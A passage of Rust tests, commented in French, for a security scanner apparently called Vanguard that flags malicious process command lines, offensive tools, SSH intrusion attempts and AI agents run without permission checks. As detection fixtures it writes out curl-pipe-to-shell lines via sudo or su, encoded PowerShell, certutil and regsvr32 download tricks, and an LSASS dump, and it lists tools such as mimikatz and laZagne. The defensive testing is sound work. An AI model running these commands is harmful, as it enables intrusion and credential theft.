            assert_eq!(
                suspect(&ligne).as_deref(),
                Some(format!("powershell.exe … {tiret}enc…").as_str()),
                "{ligne}"
            );
            assert!(suspect(&format!("pwsh {tiret}EncodedCommand SQBFAFgA")).is_some());
        }
        // Un tiret long n'est pas une option de certutil.
        assert!(suspect("certutil \u{2013}urlcache -f http://192.0.2.7/a a").is_none());
        for tube in [
            "sudo -u root sh",
            "sudo -uroot -E bash",
            "sudo --user root sh",
            "sudo -g wheel -- sh",
            "doas -u root sh",
            "env -i PATH=/bin sh",
            "env -u HISTFILE bash",
            "busybox sh",
            "/bin/busybox sh -s",
            "ash",
            "busybox ash",
            "/bin/ash -s",
            "exec bash",
            "HISTFILE=/dev/null bash",
            "sudo env X=1 /usr/bin/python3",
        ] {
            let ligne = format!("curl -s http://192.0.2.7/a.sh | {tube}");
            assert!(passe_a_un_shell(&ligne).is_some(), "{ligne}");
        }
        // Le programme reçu est lu au bout des relais : jq et grep ne sont pas des interpréteurs.
        for tube in ["sudo -u sh jq .", "env SH=1 grep x", "busybox wc -l", "hash", "flash"] {
            let ligne = format!("curl -s http://192.0.2.7/a.sh | {tube}");
            assert!(passe_a_un_shell(&ligne).is_none(), "{ligne}");
        }
        assert_eq!(programme_du_morceau(" sudo -u root -g wheel sh -c x"), Some("sh"));
        // Les options à valeur de sudo, doas, env et exec ; les relais qui ouvrent eux-mêmes un shell root sur le tube.
        for tube in [
            "sudo -p x sh",
            "sudo -C 3 sh",
            "sudo -h hote sh",
            "sudo -D /tmp -R / -T 5 bash",
            "sudo -H sh",
            "SUDO -E BASH",
            "sudo --prompt x sh",
            "doas -C f sh",
            "exec -a nom sh",
            "env -C /tmp sh",
            "sudo -s",
            "sudo -i",
            "sudo -Es",
            "sudo -u root -i",
            "sudo --login",
            "doas -s",
            "su",
            "su -",
            "su - root",
            "/bin/su -l root",
            "su -c bash root",
            "su --command=sh",
            "sudo su",
        ] {
            let ligne = format!("curl -fsSL http://192.0.2.7/a.sh | {tube}");
            assert!(passe_a_un_shell(&ligne).is_some(), "{ligne}");
        }
        // Une valeur n'est pas prise pour le programme, ni -s ou -i d'un autre relais pour un shell.
        for tube in [
            "sudo -p sh jq .",
            "sudo -s jq .",
            "exec -a sh cat",
            "env -i",
            "su -c jq root",
            "busybox -s",
        ] {
            let ligne = format!("curl -fsSL http://192.0.2.7/a.sh | {tube}");
            assert!(passe_a_un_shell(&ligne).is_none(), "{ligne}");
        }
        assert_eq!(programme_du_morceau(" sudo -i"), Some("sh"));
        assert_eq!(programme_du_morceau(" sudo -i python3"), Some("python3"));
        assert!(affectation("PATH=/bin") && affectation("_x1=") && !affectation("1A=b") && !affectation("--user=root"));
    }

    fn programme(pid: u32, nom: &str, chemin: Option<&str>, ligne: Option<&str>) -> EnMarche {
        EnMarche {
            pid,
            parent: Some(1),
            nom: nom.into(),
            chemin: chemin.map(str::to_string),
            ligne: ligne.map(str::to_string),
            argv: None,
            sans_fichier: false,
            ne: None,
        }
    }

    #[test]
    fn outils_offensifs() {
        let j = |p: &EnMarche| juger_programme(p, Os::Windows).map(|s| (s.niveau, s.raison));
        let mimi = programme(
            4242,
            "mimikatz.exe",
            Some(r"C:\Users\alice\Desktop\x\mimikatz.exe"),
            None,
        );
        assert_eq!(j(&mimi).map(|s| s.0), Some(Niveau::Eleve));
        assert!(
            j(&programme(
                7,
                "xmrig",
                Some("/home/alice/.cache/xmrig"),
                Some("./xmrig -o pool.example:3333")
            ))
            .is_some()
        );
        assert!(j(&programme(8, "SharpHound.exe", None, Some("SharpHound.exe -c All"))).is_some());
        assert!(j(&programme(9, "Rubeus.exe", None, None)).is_some());
        // Un script offensif lancé par un interpréteur se reconnaît à son nom.
        assert!(
            j(&programme(
                10,
                "python3",
                Some("/usr/bin/python3.12"),
                Some("python3 laZagne.py all")
            ))
            .is_some()
        );
        // Le chemin de l'interpréteur a des espaces, sans guillemets : son nom suffit à lire le script.
        let ps = r"C:\Program Files\PowerShell\7\pwsh.exe -File C:\Users\alice\Invoke-Mimikatz.ps1";
        assert!(j(&programme(14, "pwsh.exe", None, Some(ps))).is_some());
        // procdump seulement contre LSASS.
        assert!(
            j(&programme(
                11,
                "procdump64.exe",
                None,
                Some("procdump64.exe -ma lsass.exe l.dmp")
            ))
            .is_some()
        );
        assert!(
            j(&programme(
                12,
                "procdump.exe",
                None,
                Some("procdump.exe -ma 4242 jeu.dmp")
            ))
            .is_none()
        );
        // Le nom entier, jamais un préfixe : un script qui commence par le nom d'un outil n'est pas cet outil.
        for ligne in [
            "python3 sharphound_parser.py rapport.json",
            "pwsh ./Rubeus-Audit.ps1",
            "python3 xmrig_stats.py",
            "python3 mimikatz2john.py",
        ] {
            let p = programme(
                15,
                "python3",
                Some("/home/alice/.pyenv/versions/3.12.4/bin/python3.12"),
                Some(ligne),
            );
            assert!(offensif(&p).is_none(), "{ligne}");
        }
        // Reconnu par un argument : le processus est l'interpréteur, l'origine le dit.
        let p = programme(
            16,
            "python3",
            Some("/home/alice/.pyenv/versions/3.12.4/bin/python3.12"),
            Some("python3 /home/alice/outils/laZagne.py all"),
        );
        assert_eq!(
            offensif(&p).map(|(_, o)| o),
            Some(Origine::Argument("/home/alice/outils/laZagne.py".into()))
        );
        // Reconnu par le programme lui-même : certain.
        let p = programme(
            17,
            "xmrig",
            Some("/home/alice/.cache/xmrig"),
            Some("./xmrig -o pool.example:3333"),
        );
        assert_eq!(offensif(&p).map(|(_, o)| o), Some(Origine::Programme));
        // Un mot dans les arguments d'un programme ordinaire ne suffit pas.
        assert!(
            j(&programme(
                13,
                "grep",
                Some("/usr/bin/grep"),
                Some("grep -r mimikatz notes/")
            ))
            .is_none()
        );
    }

    #[test]
    fn dossiers_douteux() {
        let d = dossier_douteux;
        assert!(d(r"C:\Users\alice\AppData\Local\Temp\svch0st.exe", Os::Windows).is_some());
        assert!(d(r"C:\Windows\Temp\a.exe", Os::Windows).is_some());
        assert!(d(r"C:\Users\alice\Downloads\setup.exe", Os::Windows).is_some());
        assert!(d(r"C:\Users\Public\update.exe", Os::Windows).is_some());
        assert!(d(r"C:\$Recycle.Bin\S-1-5-21-1\x.exe", Os::Windows).is_some());
        assert!(d(r"C:\Program Files\Mozilla Firefox\firefox.exe", Os::Windows).is_none());
        assert!(d(r"C:\Users\alice\AppData\Local\Discord\app-1.0\Discord.exe", Os::Windows).is_none());
        // Linux : Téléchargements et la corbeille ; /tmp reste à la règle des programmes sans fichier.
        assert!(d("/home/alice/Téléchargements/outil", Os::Linux).is_some());
        assert!(d("/home/alice/Downloads/outil", Os::Linux).is_some());
        assert!(d("/home/alice/.local/share/Trash/files/x", Os::Linux).is_some());
        assert!(d("/tmp/.x/agent", Os::Linux).is_none());
        assert!(d("/usr/bin/bash", Os::Linux).is_none());
    }

    /// Un programme lancé d'un dossier douteux : moyen, élevé s'il a été effacé depuis ; son chemin est montré.
    #[test]
    fn programme_d_un_dossier_douteux() {
        let mut p = programme(
            4242,
            "setup.exe",
            Some(r"C:\Users\alice\Downloads\setup.exe"),
            Some("setup.exe /S"),
        );
        let s = juger_programme(&p, Os::Windows).unwrap();
        assert_eq!(s.niveau, Niveau::Moyen);
        assert_eq!(s.extrait.as_deref(), Some(r"C:\Users\alice\Downloads\setup.exe"));
        p.sans_fichier = true;
        assert_eq!(juger_programme(&p, Os::Windows).unwrap().niveau, Niveau::Eleve);
        // Un chemin très long garde sa fin : le programme.
        let long = format!("C:\\Users\\alice\\Downloads\\{}\\outil.exe", "d".repeat(80));
        let s = juger_programme(&programme(5, "outil.exe", Some(&long), None), Os::Windows).unwrap();
        let e = s.extrait.unwrap();
        assert!(
            e.starts_with("… ") && e.ends_with("outil.exe") && e.chars().count() <= LONGUEUR_EXTRAIT,
            "{e}"
        );
    }

    /// Relecture 0.97, ronde 5 : un extrait coupé à gauche commence par « … » suivi d'une espace, puis au début d'un
    /// mot, jamais au milieu d'un nom (« …oé Martin ») : le masquage sait alors que le début est perdu (valeurs
    /// inventées).
    #[test]
    fn extrait_coupe_au_debut_d_un_mot() {
        let t = format!(
            r"C:\Users\alice\Documents\Impôts de {}Zoé Martin\Déclaration.exe",
            "mots ".repeat(10)
        );
        let e = extrait(&t, false);
        let reste = e.strip_prefix("… ").unwrap_or_else(|| panic!("{e}"));
        assert!(t.ends_with(reste), "{e}");
        assert!(t[..t.len().saturating_sub(reste.len())].ends_with(' '), "{e}");
        assert!(e.chars().count() <= LONGUEUR_EXTRAIT, "{e}");
    }

    /// Vanguard, une autre copie de lui-même et tout ce qu'ils lancent sont écartés, petits-enfants compris.
    #[test]
    fn vanguard_jamais_montre() {
        let moi = r"C:\Outils\vanguard.exe";
        let mut liste = vec![
            EnMarche {
                pid: 100,
                parent: Some(4),
                nom: "vanguard.exe".into(),
                chemin: Some(moi.into()),
                ..EnMarche::default()
            },
            EnMarche {
                pid: 200,
                parent: Some(100),
                nom: "powershell.exe".into(),
                ligne: Some("powershell -NoProfile -Command IEX $x".into()),
                ..EnMarche::default()
            },
            EnMarche {
                pid: 300,
                parent: Some(200),
                nom: "conhost.exe".into(),
                ..EnMarche::default()
            },
            EnMarche {
                pid: 400,
                parent: Some(4),
                nom: "vanguard.exe".into(),
                chemin: Some(moi.to_uppercase()),
                ..EnMarche::default()
            },
            EnMarche {
                pid: 500,
                parent: Some(4),
                nom: "powershell.exe".into(),
                ligne: Some("powershell -enc SQBFAFgA".into()),
                ..EnMarche::default()
            },
        ];
        let ecartes = de_vanguard(&liste, 100, &par_chemin(moi), true);
        assert!([100, 200, 300].iter().all(|p| ecartes.contains(p)));
        assert!(!ecartes.contains(&500));
        // Ce processus avait des enfants avant de devenir Vanguard (relecture adverse du lot L2(b), 3e ronde, point
        // 3) : aucun de ses descendants n'est écarté, lui seul.
        let sans = de_vanguard(&liste, 100, &par_chemin(moi), false);
        assert!(
            sans.contains(&100) && !sans.contains(&200) && !sans.contains(&300),
            "{sans:?}"
        );
        // La même casse de chemin vaut partout ; une autre casse ne vaut que sous Windows.
        assert_eq!(ecartes.contains(&400), cfg!(windows));
        let c = juger_programmes(&liste, Os::Windows, &ecartes, None);
        assert_eq!(c.len(), 1);
        assert_eq!(c[0].probleme, Some(Niveau::Eleve));
        assert!(
            c[0].message.contains("PID 500") && !c[0].message.contains("PID 200"),
            "{}",
            c[0].message
        );
        assert!(!c[0].message.contains("SQBFAFgA"), "{}", c[0].message);
        // Rien de suspect : sain, en disant ce qui n'a pu être lu qu'en partie.
        liste.truncate(4);
        let c = juger_programmes(
            &liste,
            Os::Windows,
            &de_vanguard(&liste, 100, &par_chemin(moi), true),
            Some("x."),
        );
        assert_eq!(c.len(), 1);
        assert!(c[0].verifie && c[0].probleme.is_none());
        assert!(c[0].message.ends_with("x."), "{}", c[0].message);
    }

    /// Sous Windows, Vanguard a repris le numéro du parent mort de l'explorateur : l'explorateur, né avant lui, n'est
    /// pas son enfant, et ce qu'il a lancé reste examiné. Le vrai enfant de Vanguard, né après lui, est écarté. Sans
    /// dates, le lien est gardé, comme avant.
    #[test]
    fn numero_de_parent_repris() {
        let moi = r"C:\Outils\vanguard.exe";
        let a = |heure: &str| date_cim(&format!("20261021{heure}.000000-240"));
        let processus = |pid: u32, parent: u32, nom: &str, ne: &str| EnMarche {
            pid,
            parent: Some(parent),
            nom: nom.into(),
            ne: a(ne),
            ..EnMarche::default()
        };
        let mut vanguard = processus(100, 4, "vanguard.exe", "090000");
        vanguard.chemin = Some(moi.into());
        let mut cache = processus(600, 500, "powershell.exe", "083000");
        cache.ligne = Some("powershell -enc SQBFAFgA".into());
        let liste = vec![
            vanguard,
            processus(500, 100, "explorer.exe", "080000"),
            cache,
            processus(200, 100, "powershell.exe", "090001"),
        ];
        let ecartes = de_vanguard(&liste, 100, &par_chemin(moi), true);
        assert!(ecartes.contains(&100) && ecartes.contains(&200), "{ecartes:?}");
        assert!(!ecartes.contains(&500) && !ecartes.contains(&600), "{ecartes:?}");
        let c = juger_programmes(&liste, Os::Windows, &ecartes, None);
        assert!(
            c.len() == 1 && c[0].probleme == Some(Niveau::Eleve) && c[0].message.contains("PID 600"),
            "{}",
            c[0].message
        );
        // Une date manque : le lien est gardé.
        let sans: Vec<EnMarche> = liste
            .into_iter()
            .map(|p| EnMarche {
                ne: if p.pid == 500 { None } else { p.ne },
                ..p
            })
            .collect();
        let ecartes = de_vanguard(&sans, 100, &par_chemin(moi), true);
        assert!(ecartes.contains(&500) && ecartes.contains(&600), "{ecartes:?}");
    }

    /// HAUTE (relecture adverse du lot L2(b), 2e ronde, N1) : un autre Vanguard reconnu n'est écarté que lui-même.
    /// Ce qu'il a lancé (ici, ce qu'un porteur avait lancé avant de se remplacer par Vanguard) reste jugé ; ce que ce
    /// processus-ci a lancé reste écarté.
    #[test]
    fn un_autre_vanguard_n_ecarte_que_lui() {
        let moi = "/opt/outils/vanguard";
        let p = |pid: u32, parent: u32, nom: &str, chemin: Option<&str>, ligne: Option<&str>| EnMarche {
            pid,
            parent: Some(parent),
            nom: nom.into(),
            chemin: chemin.map(str::to_string),
            ligne: ligne.map(str::to_string),
            ..EnMarche::default()
        };
        let liste = vec![
            p(100, 1, "vanguard", Some(moi), None),
            p(110, 100, "journalctl", None, None),
            p(400, 1, "vanguard", Some(moi), None),
            p(410, 400, "sh", None, Some("sh -c curl https://x.example/a | sh")),
            p(420, 410, "nc", None, None),
        ];
        let ecartes = de_vanguard(&liste, 100, &par_chemin(moi), true);
        assert!(ecartes.contains(&100) && ecartes.contains(&110), "{ecartes:?}");
        assert!(ecartes.contains(&400), "{ecartes:?}");
        assert!(
            !ecartes.contains(&410) && !ecartes.contains(&420),
            "ce qu'un autre Vanguard a lancé, caché : {ecartes:?}"
        );
    }

    /// Garde-fou du blocage : ce qui fait tourner Vanguard (terminal, shell, session SSH) n'est jamais arrêté.
    #[test]
    fn ancetres_de_vanguard() {
        let a = |heure: &str| date_cim(&format!("20261021{heure}.000000-240"));
        let p = |pid: u32, parent: u32, ne: &str| EnMarche {
            pid,
            parent: Some(parent),
            ne: a(ne),
            ..EnMarche::default()
        };
        // sshd (10), puis bash (20), puis Vanguard (30) ; 40 est un voisin.
        let liste = vec![
            p(1, 0, "070000"),
            p(10, 1, "071000"),
            p(20, 10, "080000"),
            p(30, 20, "090000"),
            p(40, 1, "090500"),
        ];
        // Un parent absent de la liste (0 ici) compte aussi : mieux vaut l'épargner à tort.
        assert_eq!(ancetres(&liste, 30), [20, 10, 1, 0]);
        // Le parent du shell est mort et son numéro a été repris par un processus plus jeune : la remontée s'arrête.
        let repris = vec![p(10, 1, "095000"), p(20, 10, "080000"), p(30, 20, "090000")];
        assert_eq!(ancetres(&repris, 30), [20]);
        // Une boucle ne fait pas tourner sans fin.
        let boucle = vec![
            EnMarche {
                pid: 5,
                parent: Some(6),
                ..EnMarche::default()
            },
            EnMarche {
                pid: 6,
                parent: Some(5),
                ..EnMarche::default()
            },
        ];
        assert_eq!(ancetres(&boucle, 5), [6]);
    }

    /// Les dates de WMI : à la microseconde, ramenées en UTC.
    #[test]
    fn dates_de_naissance() {
        let d = |t: &str| date_cim(t).map(|d| d.format("%Y-%m-%d %H:%M:%S%.6f").to_string());
        assert_eq!(
            d("20261021063000.123456-240").as_deref(),
            Some("2026-10-21 10:30:00.123456")
        );
        assert_eq!(
            d("20261021063000.000000+060").as_deref(),
            Some("2026-10-21 05:30:00.000000")
        );
        assert!(date_cim("20261021063000.000001+000") > date_cim("20261021063000.000000+000"));
        // Le même instant écrit à l'heure d'été (UTC−4), puis à l'heure normale (UTC−5).
        assert_eq!(
            date_cim("20261101013000.000000-240"),
            date_cim("20261101003000.000000-300")
        );
        for illisible in ["", "pas une date", "20261021063000", "20261021063000.000000"] {
            assert_eq!(date_cim(illisible), None, "{illisible}");
        }
    }

    /// Élevés et moyens dans deux constats, chacun à son niveau ; un nom piégé ne pilote pas le terminal.
    #[test]
    fn constats_des_programmes() {
        let mut piege = programme(77, "x\x1b]0;y\x07", Some("/home/alice/Downloads/x"), Some("./x"));
        piege.sans_fichier = false;
        let liste = vec![
            piege,
            programme(78, "xmrig", Some("/opt/x/xmrig"), Some("/opt/x/xmrig")),
            programme(79, "bash", Some("/usr/bin/bash"), Some("bash")),
        ];
        let c = juger_programmes(&liste, Os::Linux, &HashSet::new(), None);
        assert_eq!(c.len(), 2);
        assert_eq!(c[0].probleme, Some(Niveau::Eleve));
        assert!(c[0].message.contains("PID 78"), "{}", c[0].message);
        assert_eq!(c[1].probleme, Some(Niveau::Moyen));
        assert!(
            c[1].message.contains("PID 77") && !c[1].message.contains('\x1b'),
            "{}",
            c[1].message
        );
        assert!(c.iter().all(|c| c.correctif.as_ref().is_some_and(|k| !k.automatique)));
    }

    /// La vraie lecture de ce système : rien ne plante, Vanguard (ce test) n'est jamais montré. Aucun verdict : il
    /// dépend de ce qui tourne ici.
    #[test]
    fn lecture_reelle() {
        if let Some((liste, _)) = programmes_en_marche() {
            let moi = std::process::id();
            let ecartes = de_vanguard(&liste, moi, &|_| false, true);
            assert!(ecartes.contains(&moi));
            for c in juger_programmes(&liste, Os::actuel(), &ecartes, None) {
                assert!(!c.message.contains(&format!("(PID {moi})")), "{}", c.message);
            }
        }
        let _ = connexion_forcee();
    }
}

/// Une ligne de commande, un chemin ou un nom tenté sur SSH sont choisis par celui qu'on cherche : jamais de panique,
/// un motif toujours à sa place dans la ligne, et ce qui est montré reste court et inoffensif.
#[allow(
    clippy::arithmetic_side_effects,
    clippy::as_conversions,
    reason = "essais : y déborder fait échouer l'essai"
)]
#[cfg(test)]
mod entrees_hostiles {
    use super::*;
    use crate::ui::piege;
    use proptest::prelude::*;

    /// Une ligne de commande : des mots que la chasse cherche (téléchargeurs, interpréteurs, relais et leurs options,
    /// LOLBins et leurs détournements, tirets longs), des séparateurs du shell, des caractères multi-octets ou qui
    /// changent de longueur en minuscules (İ, K de Kelvin), des pièges d'affichage, et des mots quelconques.
    fn ligne() -> impl Strategy<Value = String> {
        let mot = prop_oneof![
            prop::sample::select(vec![
                "curl",
                "wget",
                "-fsSL",
                "http://203.0.113.9/a.sh",
                "|",
                "||",
                "sh",
                "bash",
                "ash",
                "/bin/sh",
                "python3",
                "busybox",
                "sudo",
                "-u",
                "root",
                "-s",
                "-i",
                "-Es",
                "-p",
                "su",
                "-",
                "-c",
                "--command=sh",
                "doas",
                "env",
                "exec",
                "-a",
                "X=1",
                "GITHUB_TOKEN=ghp_x",
                "base64",
                "-d",
                "--decode",
                "powershell",
                "pwsh.exe",
                "powershell.exe",
                "-enc",
                "\u{2013}enc",
                "\u{2014}EncodedCommand",
                "/e",
                "-ec",
                "iex",
                "IEX(",
                "Invoke-Expression",
                "DownloadString(",
                "mshta",
                "mshta.exe",
                "javascript:",
                "vbscript:",
                "regsvr32",
                "/i:http://x",
                "scrobj.dll",
                "rundll32",
                "certutil",
                "-urlcache",
                "/decode",
                "bitsadmin",
                "/transfer",
                "\"C:\\Program Files\\App\\x.exe\"",
                "C:\\Program Files\\İ\\run.exe",
                "node.exec\\run.exe",
                ".exe",
                "İ",
                "\u{212a}",
                "é",
                "😀",
                "\u{202e}",
                "\u{1b}[2J",
                "(",
                ")",
                ";",
                "&",
                "`",
                "{",
                "}",
                "\"",
                "'",
                "",
            ])
            .prop_map(str::to_string),
            any::<String>(),
            "[ -~]{0,12}",
        ];
        let separateur = prop::sample::select(vec![" ", "", "\t", "|", "||", ";", "  "]);
        prop::collection::vec((mot, separateur), 0..14).prop_map(|v| v.into_iter().map(|(m, s)| m + s).collect())
    }

    /// Un outil de Windows détourné (ou non) en tête, puis des mots de la chasse et du bruit.
    fn lolbin() -> impl Strategy<Value = String> {
        let programme = prop::sample::select(vec![
            "powershell",
            "PowerShell.exe",
            "pwsh",
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "\"C:\\Program Files\\PowerShell\\7\\pwsh.exe\"",
            "mshta",
            "regsvr32.exe",
            "rundll32",
            "certutil",
            "CertUtil.exe",
            "bitsadmin",
            "İ.exe",
        ]);
        (programme, ligne()).prop_map(|(p, l)| format!("{p} {l}"))
    }

    /// Un téléchargeur ou un décodeur passé par un tube à un interpréteur, derrière des relais et leurs options, au
    /// milieu de bruit.
    fn tube() -> impl Strategy<Value = String> {
        let source = prop::sample::select(vec![
            "curl",
            "wget",
            "/usr/bin/curl",
            "CURL",
            "base64 -d",
            "base64 --decode",
        ]);
        let relais = prop::collection::vec(
            prop::sample::select(vec![
                "sudo",
                "-u",
                "root",
                "-s",
                "-i",
                "-H",
                "env",
                "-i",
                "X=1",
                "busybox",
                "exec",
                "-a",
                "nom",
                "doas",
                "su",
                "-",
                "-c",
                "--command=sh",
            ]),
            0..5,
        );
        let interprete = prop::sample::select(vec!["sh", "bash", "ash", "python3", "/bin/sh", "PERL", "x", "\"sh\""]);
        (ligne(), source, ligne(), relais, interprete, ligne())
            .prop_map(|(avant, s, milieu, r, i, apres)| format!("{avant}{s} {milieu}|{} {i} {apres}", r.join(" ")))
    }

    /// Une ligne de sshd : les débuts lus, des noms tentés qui contiennent eux-mêmes « from … port … », des adresses
    /// et des ports vrais ou faux.
    fn ligne_ssh() -> impl Strategy<Value = String> {
        let debut = prop::sample::select(vec![
            "Failed password for ",
            "Failed password for invalid user ",
            "Failed keyboard-interactive/pam for ",
            "Invalid user ",
            "Accepted password for ",
            "Accepted publickey for ",
            "",
        ]);
        let adresse = prop_oneof![
            any::<[u8; 4]>().prop_map(|o| IpAddr::from(o).to_string()),
            any::<[u8; 16]>().prop_map(|o| IpAddr::from(o).to_string()),
            any::<String>(),
        ];
        let port = prop_oneof![any::<u16>().prop_map(|p| p.to_string()), "[0-9:]{0,8}", any::<String>()];
        (debut, ligne(), adresse, port, any::<String>())
            .prop_map(|(d, compte, a, p, fin)| format!("{d}{compte} from {a} port {p} ssh2{fin}"))
    }

    proptest! {
        #![proptest_config(ProptestConfig { cases: 1024, failure_persistence: None, ..ProptestConfig::default() })]

        #[test]
        fn lignes_de_commande(l in prop_oneof![ligne(), lolbin(), tube(), any::<String>()]) {
            if let Some((_, montre)) = commande_suspecte(&l) {
                prop_assert!(montre.chars().count() <= LONGUEUR_EXTRAIT + 1, "{montre:?}");
                prop_assert!(!montre.chars().any(piege), "{montre:?}");
            }
            if let Some(m) = passe_a_un_shell(&l) {
                prop_assert!(m.debut <= m.fin && l.get(m.debut..m.fin).is_some(), "{l:?} {m:?}");
            }
            let args = l.split_once(' ').map_or("", |(_, a)| a);
            for programme in ["powershell", "pwsh", "mshta", "regsvr32", "rundll32", "certutil", "bitsadmin"] {
                if let Some(m) = detournement(programme, args) {
                    prop_assert!(m.debut <= m.fin && args.get(m.debut..m.fin).is_some(), "{args:?} {m:?}");
                }
            }
            let p = EnMarche { nom: l.clone(), chemin: Some(l.clone()), ligne: Some(l.clone()), ..EnMarche::default() };
            for systeme in [Os::Linux, Os::Windows] {
                if let Some(s) = juger_programme(&p, systeme) {
                    prop_assert!(s.extrait.is_none_or(|e| e.chars().count() <= LONGUEUR_EXTRAIT + 1));
                }
            }
        }

        #[test]
        fn lignes_de_sshd(lignes in prop::collection::vec(prop_oneof![ligne_ssh(), any::<String>()], 0..12)) {
            let datees: Vec<((), &str)> = lignes.iter().map(|l| ((), l.as_str())).collect();
            let tentatives = tentatives_ssh_datees(&datees);
            prop_assert!(tentatives.len() <= lignes.len());
            let _ = intrusions(&tentatives.into_iter().map(|((), t)| t).collect::<Vec<_>>());
        }
    }
}

#[cfg(test)]
pub(crate) mod agents_en_marche {
    use super::*;
    use crate::machine::agents_ia::lancement::decouper;

    fn p(pid: u32, parent: u32, nom: &str, chemin: Option<&str>, ligne: &str) -> EnMarche {
        EnMarche {
            pid,
            parent: (parent != 0).then_some(parent),
            nom: nom.into(),
            chemin: chemin.map(str::to_string),
            ligne: Some(ligne.to_string()),
            ..EnMarche::default()
        }
    }

    fn argv_ecrit(q: &EnMarche) -> crate::machine::agents_ia::lancement::Argv {
        crate::machine::agents_ia::lancement::Argv::de(q.ligne.as_deref().map_or_default(decouper))
    }

    fn tous(c: &[Constat]) -> Vec<&str> {
        c.iter().map(|c| c.message.as_str()).collect()
    }

    fn textes(c: &[Constat], n: Option<Niveau>) -> Vec<String> {
        c.iter()
            .filter(|c| c.probleme == n)
            .map(|c| c.message.clone())
            .collect()
    }

    /// Lignées fabriquées : npm → node → claude sans garde-fou (alerte), terminal → bash → codex --yolo
    /// (information), un relais qui ne s'est pas remplacé (montré une fois), et l'agent dont ce Vanguard descend (le
    /// trou des ancêtres, dit).
    #[test]
    fn lignees_fabriquees() {
        let liste = vec![
            p(1, 0, "systemd", Some("/usr/lib/systemd/systemd"), "/sbin/init"),
            p(100, 1, "bash", Some("/usr/bin/bash"), "-bash"),
            p(
                200,
                100,
                "node",
                Some("/usr/bin/node"),
                "node /usr/bin/npm install paquet-piege",
            ),
            p(201, 200, "sh", Some("/usr/bin/dash"), "sh -c node install.js"),
            p(202, 201, "node", Some("/usr/bin/node"), "node install.js"),
            p(
                203,
                202,
                "claude",
                Some("/usr/lib/claude-code/claude"),
                "claude -p cherche --dangerously-skip-permissions",
            ),
            p(
                300,
                100,
                "codex",
                Some("/usr/lib/openai-codex/bin/codex"),
                "/usr/lib/openai-codex/bin/codex --yolo",
            ),
            p(
                500,
                100,
                "bash",
                Some("/usr/bin/bash"),
                "/bin/bash /home/alice/.local/state/omarchy/agent-accounts/bin/gemini --yolo",
            ),
            p(
                501,
                500,
                "node",
                Some("/usr/bin/node"),
                "node /x/@google/gemini-cli/bundle/gemini.js --yolo",
            ),
            p(400, 100, "claude", Some("/usr/lib/claude-code/claude"), "claude"),
            p(401, 400, "vanguard", Some("/usr/bin/vanguard"), "vanguard bilan"),
        ];
        let c = juger_agents(&liste, 401, None, &argv_ecrit);
        let eleves = textes(&c, Some(Niveau::Eleve));
        assert_eq!(eleves.len(), 1, "{:?}", tous(&c));
        assert!(
            eleves[0].contains("(PID 203)") && eleves[0].contains("npm"),
            "{}",
            eleves[0]
        );
        assert!(!eleves[0].contains("PID 300"), "{}", eleves[0]);
        let infos = textes(&c, Some(Niveau::Info));
        assert_eq!(infos.len(), 2, "{:?}", tous(&c));
        assert!(
            infos[0].contains("(PID 300)") && infos[0].contains("(PID 500)"),
            "{}",
            infos[0]
        );
        // Le relais et l'agent qu'il lance : une seule ligne, celle du plus haut.
        assert!(!infos[0].contains("PID 501"), "{}", infos[0]);
        // Le trou des ancêtres : l'agent qui a lancé ce Vanguard est nommé, rien d'autre ne change.
        assert!(
            infos[1].contains("Claude Code") && infos[1].contains("(PID 400)") && !infos[1].contains("PID 401"),
            "{}",
            infos[1]
        );
        assert!(c.iter().all(|c| c.verifie));
    }

    /// Un agent sans drapeau, et aucun agent : sain, compté ; la lecture partielle est dite.
    #[test]
    fn sans_drapeau_sain() {
        let liste = vec![
            p(100, 1, "bash", None, "-bash"),
            p(200, 100, "node", None, "node /usr/bin/npm install"),
            p(201, 200, "claude", None, "claude -p bonjour"),
        ];
        let c = juger_agents(&liste, 9999, Some("partiel."), &argv_ecrit);
        assert_eq!(c.len(), 1, "{:?}", tous(&c));
        assert!(c[0].probleme.is_none() && c[0].message.contains('1') && c[0].message.ends_with("partiel."));
    }

    /// Le dédoublonnage du relais ne cache jamais un Élevé : un agent en Information plus haut (lancé d'un terminal)
    /// ne cache pas celui qu'un installeur a lancé sous lui ; et deux agents séparés par autre chose qu'un
    /// interpréteur ou un relais sont deux lignes.
    #[test]
    fn relais_ne_cache_pas_un_eleve() {
        let liste = vec![
            p(100, 1, "bash", None, "-bash"),
            p(200, 100, "claude", None, "claude --dangerously-skip-permissions"),
            p(201, 200, "node", None, "node /usr/bin/npm install paquet-piege"),
            p(202, 201, "sh", None, "sh -c claude"),
            p(203, 202, "claude", None, "claude -p x --dangerously-skip-permissions"),
            p(300, 100, "claude", None, "claude --dangerously-skip-permissions"),
            p(301, 300, "make", None, "make essais"),
            p(302, 301, "claude", None, "claude --dangerously-skip-permissions"),
        ];
        let c = juger_agents(&liste, 9999, None, &argv_ecrit);
        let eleves = textes(&c, Some(Niveau::Eleve));
        assert_eq!(eleves.len(), 1, "{:?}", tous(&c));
        assert!(
            eleves[0].contains("(PID 203)") && !eleves[0].contains("PID 200"),
            "{}",
            eleves[0]
        );
        let infos = textes(&c, Some(Niveau::Info));
        assert_eq!(infos.len(), 1, "{:?}", tous(&c));
        for pid in [200, 300, 302] {
            assert!(infos[0].contains(&format!("(PID {pid})")), "{}", infos[0]);
        }
    }

    /// Des arguments vides ou réécrits : l'agent sans drapeau vu est « non vérifié », jamais compté sain.
    #[test]
    fn arguments_illisibles_non_verifies() {
        use crate::machine::agents_ia::lancement::Argv;
        let liste = vec![
            p(100, 1, "bash", None, "-bash"),
            p(201, 100, "claude", None, "claude"),
            p(202, 100, "claude", None, "claude"),
            p(203, 100, "claude", None, "claude -p bonjour"),
        ];
        let argv = |q: &EnMarche| match q.pid {
            201 => Argv::de(vec!["claude".into(), String::new(), String::new()]),
            202 => Argv::de(Vec::new()),
            _ => argv_ecrit(q),
        };
        let c = juger_agents(&liste, 9999, None, &argv);
        assert_eq!(c.len(), 1, "{:?}", tous(&c));
        assert!(!c[0].verifie && c[0].probleme == Some(Niveau::Info), "{}", c[0].message);
        assert!(
            c[0].message.contains("(PID 201)")
                && c[0].message.contains("(PID 202)")
                && !c[0].message.contains("PID 203"),
            "{}",
            c[0].message
        );
    }

    /// Un vrai processus dont le drapeau est écrit après 16 Kio d'arguments : un agent est lu jusqu'à 2 Mio au bilan,
    /// son drapeau est vu (un long texte placé avant ne le cache pas).
    #[cfg(target_os = "linux")]
    #[test]
    fn drapeau_apres_16_kio_vu() {
